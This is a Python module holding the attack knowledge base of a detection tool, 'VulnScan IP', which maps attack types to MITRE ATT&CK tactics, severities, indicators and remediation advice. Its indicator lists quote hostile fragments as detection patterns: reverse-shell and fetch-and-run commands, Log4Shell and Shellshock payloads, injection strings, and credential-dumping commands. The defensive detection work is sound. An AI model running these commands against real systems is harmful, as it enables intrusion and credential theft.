"""Attack knowledge base: every attack type VulnScan IP can detect.

Each entry drives the detection cards, the Attack Library page, the kill-chain
strip, MITRE ATT&CK mapping and the remediation advice in reports.
"""

SEVERITIES = ["info", "low", "medium", "high", "critical"]
SEV_RANK = {s: i for i, s in enumerate(SEVERITIES)}
SEV_WEIGHT = {"info": 1, "low": 4, "medium": 12, "high": 25, "critical": 40}

# Kill-chain strip, in attack order (MITRE ATT&CK enterprise tactics, condensed)
STAGES = [
    ("reconnaissance", "Reconnaissance", "TA0043"),
    ("initial_access", "Initial Access", "TA0001"),
    ("credential_access", "Credential Access", "TA0006"),
    ("execution", "Execution", "TA0002"),
    ("privilege_escalation", "Privilege Escalation", "TA0004"),
    ("persistence", "Persistence", "TA0003"),
    ("defense_evasion", "Defense Evasion", "TA0005"),
    ("lateral_movement", "Lateral Movement", "TA0008"),
    ("command_and_control", "Command & Control", "TA0011"),
    ("exfiltration", "Exfiltration", "TA0010"),
    ("impact", "Impact", "TA0040"),
]
STAGE_LABEL = {k: v for k, v, _ in STAGES}
STAGE_ORDER = {k: i for i, (k, _, _) in enumerate(STAGES)}


def _a(name, stage, severity, mitre, description, indicators, remediation, category=None):
    return {
        "name": name,
        "stage": stage,
        "severity": severity,
        "mitre": [{"id": m[0], "name": m[1]} for m in mitre],
        "description": description,
        "indicators": indicators,
        "remediation": remediation,
        "category": category or STAGE_LABEL[stage],
    }


ATTACKS = {
    # ---------------------------------------------------------------- recon
    "port_scan": _a(
        "Port scan", "reconnaissance", "medium",
        [("T1595.001", "Active Scanning: Scanning IP Blocks"), ("T1046", "Network Service Discovery")],
        "One source probes many TCP/UDP ports on a host to find exposed services. Tools: Nmap, Masscan, ZMap. Usually the first step before exploitation.",
        ["Many distinct destination ports from one source in a short window", "Firewall BLOCK/DROP entries on closed ports", "IDS 'SCAN' signatures (e.g. ET SCAN Nmap)", "SYN packets with small TCP window (1024)"],
        ["Block the source at the perimeter firewall", "Expose only required ports; close or filter the rest", "Enable port-scan detection (psad, Suricata) and rate limiting"],
    ),
    "network_sweep": _a(
        "Network sweep", "reconnaissance", "medium",
        [("T1595.001", "Active Scanning: Scanning IP Blocks"), ("T1018", "Remote System Discovery")],
        "One source contacts the same port on many hosts to discover live systems (horizontal scan).",
        ["Same destination port, many destination IPs, one source", "Bursts of connection attempts across a subnet"],
        ["Block the source", "Segment the network so one host cannot reach every subnet"],
    ),
    "web_scan": _a(
        "Web vulnerability scan", "reconnaissance", "medium",
        [("T1595.002", "Active Scanning: Vulnerability Scanning"), ("T1595.003", "Active Scanning: Wordlist Scanning")],
        "Automated scanner (Nikto, Nuclei, WPScan, Acunetix, gobuster...) requests hundreds of known-vulnerable or sensitive paths looking for weaknesses.",
        ["Scanner User-Agent (Nikto, sqlmap, Nuclei, WPScan...)", "Bursts of 404s on paths like /.env, /.git/config, /phpmyadmin", "IDS 'WEB_SERVER ... Scan' alerts"],
        ["Block or rate-limit the scanner IP", "Put a WAF in front of the site", "Make sure none of the probed files exist on the server"],
    ),
    "dir_bruteforce": _a(
        "Directory / file enumeration", "reconnaissance", "medium",
        [("T1595.003", "Active Scanning: Wordlist Scanning"), ("T1083", "File and Directory Discovery")],
        "Wordlist-driven guessing of URLs (dirb, gobuster, ffuf) to find hidden admin panels, backups and APIs.",
        ["High volume of 404/403 from one IP", "Many distinct, unrelated paths in seconds"],
        ["Rate-limit 404s per client (fail2ban / nginx limit_req)", "Remove backup and test files from the web root"],
    ),
    "sensitive_file_probe": _a(
        "Sensitive file probing", "reconnaissance", "low",
        [("T1595.003", "Active Scanning: Wordlist Scanning")],
        "Requests for secrets and config files: .env, .git/config, wp-config.php.bak, backup.zip, db dumps, server-status.",
        ["Requests for dotfiles, backups, VCS folders, debug endpoints"],
        ["Verify these files are not reachable (expect 404/403)", "Deny dotfiles and backups in the web server config"],
    ),
    # --------------------------------------------------------- initial access
    "sqli": _a(
        "SQL injection", "initial_access", "high",
        [("T1190", "Exploit Public-Facing Application")],
        "Attacker injects SQL through request parameters to bypass logins, read or destroy database data. sqlmap automates it.",
        ["' OR 1=1--, UNION SELECT, SLEEP(), information_schema in URLs", "HTTP 500 errors after crafted input (input reached the DB)", "sqlmap User-Agent", "IDS 'SQL Injection' alerts"],
        ["Use parameterized queries / prepared statements everywhere", "Check DB logs for unexpected queries in the attack window", "Deploy WAF rules (OWASP CRS) and least-privilege DB accounts"],
        category="Web attack",
    ),
    "xss": _a(
        "Cross-site scripting (XSS)", "initial_access", "medium",
        [("T1189", "Drive-by Compromise"), ("T1059.007", "Command and Scripting Interpreter: JavaScript")],
        "Script injected into pages to steal sessions or act as the victim user.",
        ["<script>, onerror=, javascript:, document.cookie in requests"],
        ["Context-aware output encoding", "Content-Security-Policy header", "HttpOnly + SameSite cookies"],
        category="Web attack",
    ),
    "path_traversal": _a(
        "Path traversal / LFI", "initial_access", "high",
        [("T1190", "Exploit Public-Facing Application"), ("T1083", "File and Directory Discovery")],
        "../ sequences or wrappers (php://, file://) used to read files outside the web root such as /etc/passwd.",
        ["../../, %2e%2e%2f, /etc/passwd, php://filter, win.ini in requests"],
        ["Canonicalize and whitelist file paths", "Run the web server with minimal file permissions"],
        category="Web attack",
    ),
    "rfi": _a(
        "Remote file inclusion", "initial_access", "high",
        [("T1190", "Exploit Public-Facing Application"), ("T1105", "Ingress Tool Transfer")],
        "A parameter is pointed at an attacker-hosted script so the server fetches and runs it.",
        ["Parameters like ?page=http://evil/x.txt"],
        ["Disable allow_url_include / remote includes", "Whitelist include targets"],
        category="Web attack",
    ),
    "cmd_injection": _a(
        "OS command injection", "initial_access", "critical",
        [("T1190", "Exploit Public-Facing Application"), ("T1059.004", "Command and Scripting Interpreter: Unix Shell")],
        "Shell metacharacters (; | ` $()) smuggle commands into server-side calls.",
        [";id, |whoami, `uname -a`, $(curl ...) in parameters"],
        ["Never pass user input to a shell; use exec with argument arrays", "Patch the vulnerable endpoint and check for follow-on activity"],
        category="Web attack",
    ),
    "log4shell": _a(
        "Log4Shell (CVE-2021-44228)", "initial_access", "critical",
        [("T1190", "Exploit Public-Facing Application"), ("T1203", "Exploitation for Client Execution")],
        "JNDI lookup strings like ${jndi:ldap://...} that make vulnerable Log4j 2 load remote code.",
        ["${jndi:, ${${lower:j}ndi, ${::-j} in headers, URLs or form fields"],
        ["Upgrade Log4j to 2.17.1+", "Block outbound LDAP/RMI from servers", "Hunt for callbacks to the JNDI host"],
        category="Web attack",
    ),
    "shellshock": _a(
        "Shellshock (CVE-2014-6271)", "initial_access", "high",
        [("T1190", "Exploit Public-Facing Application")],
        "Bash function-definition payload '() { :; };' in headers to run commands through CGI scripts.",
        ["() { :; }; in User-Agent / Referer / Cookie"],
        ["Patch bash", "Remove unused CGI scripts"],
        category="Web attack",
    ),
    "ssrf": _a(
        "Server-side request forgery", "initial_access", "high",
        [("T1190", "Exploit Public-Facing Application"), ("T1552.005", "Unsecured Credentials: Cloud Instance Metadata API")],
        "The server is tricked into requesting internal URLs such as the cloud metadata service (169.254.169.254).",
        ["169.254.169.254, metadata.google.internal, http://localhost in parameters"],
        ["Whitelist outbound destinations", "Enforce IMDSv2 / block metadata from apps"],
        category="Web attack",
    ),
    "xxe": _a(
        "XML external entity (XXE)", "initial_access", "high",
        [("T1190", "Exploit Public-Facing Application")],
        "Malicious XML entities read local files or trigger SSRF through the XML parser.",
        ["<!ENTITY ... SYSTEM \"file:///...\"> in request bodies or parameters"],
        ["Disable DTDs / external entities in XML parsers"],
        category="Web attack",
    ),
    "webshell": _a(
        "Web shell access", "persistence", "critical",
        [("T1505.003", "Server Software Component: Web Shell")],
        "Requests to a script that executes attacker commands on the web server (c99, r57, WSO, cmd.php).",
        ["Requests to shell.php, cmd.php, c99.php with ?cmd= parameters"],
        ["Take the server offline and remove the shell", "Find how it was uploaded; reimage if unsure"],
    ),
    "sensitive_data_exposure": _a(
        "Sensitive file exposed", "initial_access", "critical",
        [("T1552.001", "Unsecured Credentials: Credentials In Files"), ("T1213", "Data from Information Repositories")],
        "A secret or backup file (.env, .git, DB dump, private key) was served successfully (HTTP 2xx).",
        ["HTTP 200 responses for .env, .git/config, *.sql, backups"],
        ["Remove the file from the web root now", "Rotate every credential it contained", "Deny dotfiles and backups in server config"],
    ),
    # ------------------------------------------------------ credential access
    "brute_force": _a(
        "Brute-force login", "credential_access", "high",
        [("T1110.001", "Brute Force: Password Guessing"), ("T1110.003", "Brute Force: Password Spraying")],
        "Repeated login attempts against SSH, FTP, mail, databases, web logins or Windows/RDP to guess passwords.",
        ["Many 'Failed password' / 'Invalid user' from one IP", "Many usernames tried (admin, root, oracle, test...)", "IDS 'SSH Brute Force' alerts", "Windows 4625 bursts"],
        ["Block the source IP and enable fail2ban", "Disable SSH password login (keys only) and root login", "Enforce MFA and strong passwords"],
    ),
    "password_spray": _a(
        "Password spraying", "credential_access", "high",
        [("T1110.003", "Brute Force: Password Spraying")],
        "Few passwords tried across many accounts to avoid lockouts.",
        ["Many distinct usernames, 1-3 attempts each, one source"],
        ["Enable MFA", "Alert on failures across many accounts from one IP"],
    ),
    "account_compromise": _a(
        "Account compromised (successful brute force)", "initial_access", "critical",
        [("T1078", "Valid Accounts"), ("T1110", "Brute Force")],
        "A login SUCCEEDED from an IP that was guessing passwords or attacking the host: the attacker now holds valid credentials.",
        ["'Accepted password' after a run of 'Failed password' from the same IP", "Successful login from a scanning/attacking IP"],
        ["Disable the account and kill its sessions now", "Reset its password and keys; review authorized_keys and sudo rights", "Investigate everything done in the session"],
    ),
    "root_login": _a(
        "Direct root login", "privilege_escalation", "high",
        [("T1078.003", "Valid Accounts: Local Accounts")],
        "Remote login straight into root, bypassing individual accountability.",
        ["'Accepted ... for root from <ip>'"],
        ["Set PermitRootLogin no", "Use named accounts + sudo"],
    ),
    "credential_dumping": _a(
        "Credential dumping", "credential_access", "critical",
        [("T1003", "OS Credential Dumping"), ("T1552.001", "Unsecured Credentials: Credentials In Files")],
        "Reading password hashes or secrets: /etc/shadow, mimikatz, LSASS dumps, SAM hive, SSH private keys.",
        ["cat /etc/shadow, mimikatz, sekurlsa, procdump lsass, reg save hklm\\sam"],
        ["Treat all credentials on the host as stolen; rotate them", "Isolate and investigate the host"],
    ),
    # ---------------------------------------------------- execution / privesc
    "priv_esc": _a(
        "Privilege escalation", "privilege_escalation", "high",
        [("T1548.003", "Abuse Elevation Control Mechanism: Sudo and Sudo Caching"), ("T1068", "Exploitation for Privilege Escalation")],
        "A user obtains root/administrator rights: sudo to a root shell, su to root, setuid tricks, or Windows admin-group changes.",
        ["sudo ... COMMAND=/bin/bash", "su root / 'user NOT in sudoers'", "chmod u+s, Windows 4672/4732"],
        ["Review sudoers; remove 'ALL' shell access", "Audit what ran as root after the escalation"],
    ),
    "malware_download": _a(
        "Malware download (ingress tool transfer)", "command_and_control", "critical",
        [("T1105", "Ingress Tool Transfer"), ("T1564.001", "Hide Artifacts: Hidden Files and Directories")],
        "curl/wget/certutil pulling a script or binary from an attacker host, often into /tmp as a hidden file.",
        ["curl -s http://<ip>/payload.sh -o /tmp/.x", "wget ... | sh", "certutil -urlcache -f http://..."],
        ["Quarantine and hash the file before deleting it", "Block the download host", "Hunt for execution and persistence that followed"],
    ),
    "reverse_shell": _a(
        "Reverse shell command", "execution", "critical",
        [("T1059.004", "Command and Scripting Interpreter: Unix Shell"), ("T1095", "Non-Application Layer Protocol")],
        "Command that connects a shell back to the attacker: bash -i >& /dev/tcp/..., nc -e, mkfifo, python pty.",
        ["/dev/tcp/<ip>/<port>, nc -e /bin/sh, socat exec:, pty.spawn"],
        ["Isolate the host", "Kill the process and block the callback IP"],
    ),
    "suspicious_execution": _a(
        "Suspicious command execution", "execution", "high",
        [("T1059", "Command and Scripting Interpreter"), ("T1027", "Obfuscated Files or Information")],
        "Obfuscated or dangerous commands: base64 | sh, chmod +x in /tmp, encoded PowerShell, Invoke-Expression.",
        ["base64 -d | bash", "chmod +x /tmp/...", "powershell -enc <base64>", "IEX (New-Object Net.WebClient)"],
        ["Investigate the parent process and user", "Block script execution from temp directories"],
    ),
    "crypto_miner": _a(
        "Crypto-miner", "impact", "high",
        [("T1496", "Resource Hijacking")],
        "Coin-mining software (xmrig, stratum+tcp pools) stealing CPU.",
        ["xmrig, minerd, stratum+tcp://, connections to port 3333/14444"],
        ["Kill the miner, remove persistence, find the entry point"],
    ),
    # ---------------------------------------------------------- persistence
    "persistence": _a(
        "Persistence mechanism", "persistence", "high",
        [("T1136.001", "Create Account: Local Account"), ("T1053.003", "Scheduled Task/Job: Cron"), ("T1098.004", "Account Manipulation: SSH Authorized Keys"), ("T1543.002", "Create or Modify System Process: Systemd Service")],
        "Backdoors that survive reboot: new users, cron jobs, SSH authorized_keys, new services, Windows run keys / scheduled tasks.",
        ["useradd / usermod -aG sudo", "crontab edits, /etc/cron.*", "authorized_keys writes", "Windows 4720, 4732, 7045, 4698"],
        ["Remove unknown users, keys, cron entries and services", "Compare against a known-good baseline"],
    ),
    # -------------------------------------------------------- defense evasion
    "defense_evasion": _a(
        "Log tampering / defense evasion", "defense_evasion", "high",
        [("T1070.002", "Indicator Removal: Clear Linux or Mac System Logs"), ("T1070.001", "Indicator Removal: Clear Windows Event Logs"), ("T1562.004", "Impair Defenses: Disable or Modify System Firewall")],
        "Covering tracks: clearing history or logs, disabling the firewall, SELinux or auditd.",
        ["history -c, unset HISTFILE, rm /var/log/*", "ufw disable, iptables -F, setenforce 0", "Windows 1102 (audit log cleared)"],
        ["Forward logs to a remote/immutable store", "Re-enable protections and treat the host as compromised"],
    ),
    # ------------------------------------------------------- lateral movement
    "lateral_movement": _a(
        "Lateral movement", "lateral_movement", "high",
        [("T1021.004", "Remote Services: SSH"), ("T1021.002", "Remote Services: SMB/Windows Admin Shares"), ("T1021.001", "Remote Services: RDP")],
        "A compromised machine starts connecting to other internal hosts over SSH, SMB, RDP or WinRM.",
        ["Internal SSH/SMB/RDP sessions originating from a compromised host"],
        ["Isolate the compromised host", "Restrict east-west traffic with segmentation"],
    ),
    # -------------------------------------------------------------- C2 / exfil
    "c2_beacon": _a(
        "C2 beaconing / reverse shell", "command_and_control", "critical",
        [("T1071", "Application Layer Protocol"), ("T1571", "Non-Standard Port"), ("T1573", "Encrypted Channel")],
        "An infected host calls home to an attacker server on a fixed interval: a live remote-control channel.",
        ["Outbound connections to the same external IP:port at regular intervals", "Ports like 4444, 1337, 31337", "IDS 'MALWARE-CNC' alerts"],
        ["Isolate the host immediately", "Block the C2 IP/domain at the egress firewall", "Image the host for forensics, then rebuild"],
    ),
    "c2_connection": _a(
        "Suspicious outbound connection", "command_and_control", "high",
        [("T1571", "Non-Standard Port"), ("T1095", "Non-Application Layer Protocol")],
        "Internal host connecting out to an external IP on a port typically used by malware, RATs, IRC bots or Tor.",
        ["Outbound to ports 4444, 1337, 6667, 9001...", "IDS trojan / backdoor alerts"],
        ["Identify the process making the connection", "Block egress except to required destinations"],
    ),
    "data_exfil": _a(
        "Data exfiltration", "exfiltration", "high",
        [("T1041", "Exfiltration Over C2 Channel"), ("T1048", "Exfiltration Over Alternative Protocol")],
        "Unusually large outbound transfers to an external destination.",
        ["Large outbound byte counts to one external IP", "Uploads after a compromise"],
        ["Identify what data left and notify as required", "Block the destination; add egress monitoring/DLP"],
    ),
    "dns_tunnel": _a(
        "DNS tunneling", "exfiltration", "high",
        [("T1071.004", "Application Layer Protocol: DNS"), ("T1048.003", "Exfiltration Over Unencrypted Non-C2 Protocol")],
        "Data or commands hidden in long, random-looking DNS subdomains.",
        ["Very long / high-entropy DNS labels", "Hundreds of unique subdomains of one domain"],
        ["Block the domain", "Force DNS through a monitored resolver"],
    ),
    # ----------------------------------------------------------------- impact
    "dos": _a(
        "Denial of service / flood", "impact", "high",
        [("T1498", "Network Denial of Service"), ("T1499", "Endpoint Denial of Service")],
        "Request or packet floods that exhaust the server.",
        ["Hundreds of requests per minute from one IP", "SYN floods", "IDS DoS alerts"],
        ["Rate-limit per client", "Use upstream DDoS protection / CDN"],
    ),
    # -------------------------------------------------------------- generic
    "ids_alert": _a(
        "IDS alert", "initial_access", "low",
        [],
        "Network IDS (Snort/Suricata) signature that does not map to a more specific attack type.",
        ["Snort/Suricata alert lines"],
        ["Review the signature; tune it if it is noisy"],
        category="IDS",
    ),
    "fw_blocked": _a(
        "Blocked connection attempts", "reconnaissance", "low",
        [("T1595", "Active Scanning")],
        "The firewall repeatedly dropped traffic from this source.",
        ["Many BLOCK/DROP/DENY firewall entries for one source"],
        ["No action needed if blocks are expected; block permanently if persistent"],
        category="Firewall",
    ),
    "account_lockout": _a(
        "Account lockout", "credential_access", "medium",
        [("T1110", "Brute Force")],
        "Accounts locked after too many failed logins: a sign of guessing.",
        ["Windows 4740, 'account locked' messages"],
        ["Find the source of the failed logins"],
    ),
    "suspicious_discovery": _a(
        "Post-exploitation discovery", "execution", "medium",
        [("T1082", "System Information Discovery"), ("T1033", "System Owner/User Discovery")],
        "Reconnaissance commands run on a host (whoami, id, uname -a, net user, systeminfo), often right after a break-in.",
        ["whoami, id, uname -a, cat /etc/passwd, net user, ipconfig /all"],
        ["Check who ran them and from where"],
    ),
}


def library():
    """Public, JSON-friendly attack library ordered by kill-chain stage."""
    out = []
    for key, a in ATTACKS.items():
        out.append({"type": key, **a, "stage_label": STAGE_LABEL[a["stage"]]})
    out.sort(key=lambda x: (STAGE_ORDER[x["stage"]], -SEV_RANK[x["severity"]], x["name"]))
    return out
